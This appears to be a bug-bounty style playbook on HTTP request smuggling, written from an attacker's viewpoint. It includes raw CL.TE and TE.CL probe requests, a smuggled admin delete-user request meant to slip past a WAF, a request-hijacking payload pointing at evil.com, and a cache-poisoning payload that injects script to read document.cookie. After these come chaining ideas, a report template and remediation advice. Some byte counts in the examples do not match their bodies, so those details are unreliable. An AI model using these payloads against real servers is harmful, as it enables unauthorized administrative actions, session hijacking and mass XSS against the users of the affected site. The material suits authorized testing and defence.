## Summary

HTTP request smuggling exploits a desynchronization between front-end and back-end servers. The front-end sees one request boundary. The back-end sees a different one. You smuggle a malicious request inside a legitimate one. You bypass WAF rules, poison caches, hijack user requests, and achieve account takeover. This is the highest-impact web vulnerability because it compromises the infrastructure layer, not just an application endpoint.

## Attacker Mindset

*"The front-end proxy and the back-end application server disagree on where this HTTP request ends. The proxy uses Content-Length. The back-end uses Transfer-Encoding. Or both use Transfer-Encoding but handle chunked encoding differently. I craft a request that the proxy considers complete but the back-end considers incomplete. The back-end waits for more data. The next request the proxy sends arrives as the continuation of my smuggled prefix. I control what the back-end interprets as the next user's request."*

You probe every endpoint that supports POST. You send ambiguous requests with both `Content-Length` and `Transfer-Encoding` headers. You watch for time delays, response mismatches, and error pages that reveal the processing difference.

You classify the smuggling type:

- **CL.TE**: Front-end uses `Content-Length`, back-end uses `Transfer-Encoding`. You use `Transfer-Encoding: chunked` with a crafted body. The front-end sees the body as complete based on `Content-Length`. The back-end reads the chunked body and waits for the next chunk.

- **TE.CL**: Front-end uses `Transfer-Encoding`, back-end uses `Content-Length`. You use `Transfer-Encoding: chunked` and `Content-Length`. The front-end processes the chunked body. The back-end uses `Content-Length` to determine the body end.

- **TE.TE**: Both use `Transfer-Encoding` but parse it differently. You obfuscate the header with spaces, tabs, or newlines: `Transfer-Encoding: xchunked`, `Transfer-Encoding : chunked`, `Transfer-Encoding:[tab]chunked`. One server accepts the obfuscated version, the other ignores it.

## Impact Amplification Strategy

1. **WAF bypass.** The front-end proxy runs the WAF. You smuggle a request that the proxy never inspects because it considers the request complete. The back-end processes your smuggled payload directly. SQL injection, command injection, and path traversal that the WAF would normally block pass through.

2. **Cache poisoning.** You smuggle a prefix that the back-end prepends to the next user's request. You store a malicious response in the cache. Every user who hits the cached resource receives your poisoned content.

3. **User request hijacking.** You smuggle a request that captures the next user's request body, headers, or authentication tokens. The back-end appends the next user's request to your smuggled request and sends you their data.

4. **Internal endpoint access.** You smuggle requests to internal-only endpoints (`/admin`, `/api/internal`, `/debug`) that are not exposed to the internet. The front-end blocks external access, but a smuggled request originates from the front-end itself and bypasses the restriction.

5. **Cross-user data exposure.** You smuggle a request that redirects the next user's authenticated request to your server. The user's session cookie and private data leak to your controlled endpoint.

## Attack Chain

**Step 1: Detect CL.TE vulnerability**

```
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

If the response takes extra time or the server returns an error, the back-end is waiting for the "X" as the next chunk. The front-end saw 6 bytes as the body (`0\r\nX`) and considered the request complete. The back-end saw `0` as the end-of-chunks marker and waits for the next chunk or request.

**Step 2: Confirm with timing attack**

```
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

10
GPOST /404 HTTP/1.1
X-
0
```

Send this. If the next request on the same connection returns a 404 for `/404`, you confirmed smuggling.

**Step 3: Smuggle past WAF for admin access**

```
POST / HTTP/1.1
Host: target.com
Content-Length: 99
Transfer-Encoding: chunked

0

GET /admin/delete-user?id=1337 HTTP/1.1
Host: localhost
X-Ignore: X
```

The WAF inspects `POST /` with a 99-byte body. It never sees the smuggled `GET /admin/delete-user` request. The back-end processes it as a separate request from `localhost`.

**Step 4: Hijack next user's request**

```
POST / HTTP/1.1
Host: target.com
Content-Length: 80
Transfer-Encoding: chunked

0

GET / HTTP/1.1
Host: evil.com
X-Forwarded-For: x
X-Forwarded-Host: x
```

The next user's request arrives appended to your smuggled prefix. Their request line and headers become part of your request. The back-end sends their data to your server in the `X-Forwarded-Host` value or redirects them to `evil.com` with their authentication context.

**Step 5: Poison the cache**

```
POST / HTTP/1.1
Host: target.com
Content-Length: 120
Transfer-Encoding: chunked

0

GET /static/script.js HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com<script>alert(document.cookie)</script>

X-
```

On a shared hosting setup, the back-end uses `X-Forwarded-Host` to construct the JavaScript path. The cache stores the malicious version of `script.js`. All users receive the XSS payload.

## CVSS Vector & Score

**CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H -- 9.1 (Critical)**

- Network vector, low complexity, no privileges required, no user interaction.
- This is a server-side infrastructure vulnerability. The attacker controls what the back-end processes. Full compromise of confidentiality, integrity, and availability follows.
- Scope is unchanged (the affected component is the server), but all three impact metrics are High.

## Chaining Opportunities

**Chain with Cache Poisoning:** Smuggle a request to a static resource endpoint. Include a header the origin reflects. The cache stores the poisoned response. All users who request the static resource execute your payload. You turn a request-smuggling bug into a mass XSS delivery mechanism.

**Chain with Open Redirect:** Smuggle a request to a redirect endpoint with a `redirect_uri` parameter pointing to your phishing page. The next user's browser receives a redirect to your domain. You combine open redirect with the infrastructure-level smuggling to bypass URL validation that only examines externally visible requests.

**Chain with CORS Misconfiguration:** Smuggle a `OPTIONS` request to an internal API endpoint that returns permissive CORS headers. The response might include `Access-Control-Allow-Origin: *` for internal origins. Cache this response. External users can now make cross-origin requests to the internal API directly from the browser.

**Chain with Session Poisoning:** Smuggle a `Set-Cookie` header into the next user's response. You set their session to a known identifier. The user continues browsing with the session you control. When they authenticate, you hijack their account.

**Chain with DNS Rebinding:** Smuggle a request that forces the next user to make requests to an attacker-controlled domain. Combine with DNS rebinding to bypass same-origin policy against internal services.

## Report Template

**Title:** HTTP Request Smuggling (CL.TE/TE.CL/TE.TE) — [FRONT-END] vs [BACK-END] Desynchronization

**Severity:** Critical (CVSS 9.1)

**Description:** The front-end server [NAME] and back-end server [NAME] disagree on HTTP request boundaries. [FRONT-END] uses [Content-Length/Transfer-Encoding] to determine the request body end, while [BACK-END] uses [Content-Length/Transfer-Encoding]. This desynchronization allows an attacker to smuggle arbitrary HTTP requests that bypass front-end security controls.

**Steps to Reproduce:**

1. Send the following request to the target application
2. Observe [TIMING DIFFERENCE / 404 for smuggled path / CACHE POISON]
3. Send a second request on the same connection to confirm the prefix was processed by the back-end

**Smuggling Probe:**

```
[FULL RAW REQUEST]
```

**Exploitation:** Send the following request to access [INTERNAL ENDPOINT / POISON CACHE / HIJACK REQUESTS]:

```
[FULL EXPLOIT REQUEST]
```

**Impact:** WAF bypass allows direct attacks on back-end services. Cache poisoning exposes all users to XSS. Request hijacking leaks authentication tokens and sensitive data. An attacker can achieve full server compromise through chained exploitation.

**Remediation:** Disable HTTP keep-alive between front-end and back-end. Use HTTP/2 end-to-end. Ensure both servers agree on request boundary detection. Reject requests with ambiguous or conflicting Content-Length and Transfer-Encoding headers. Use a single consistent method for body length determination.

## Business Risk

Request smuggling compromises the entire HTTP processing pipeline. An attacker bypasses WAF, mod_security, rate limiting, IP allowlisting, and authentication middleware. Every security control implemented at the proxy layer becomes irrelevant. The attacker speaks directly to the back-end as if the proxy does not exist.

Financial risk includes data breach costs (average $4.45M per incident in 2023), PCI DSS non-compliance fines, regulatory penalties under GDPR up to 4% of global annual revenue, and complete system compromise requiring full infrastructure rebuild. Customer data exposed through smuggled request hijacking triggers mandatory breach notification across multiple jurisdictions. The remediation time averages 60-90 days because fixing the desynchronization requires coordination between infrastructure teams and application developers, and the fix often breaks existing functionality.
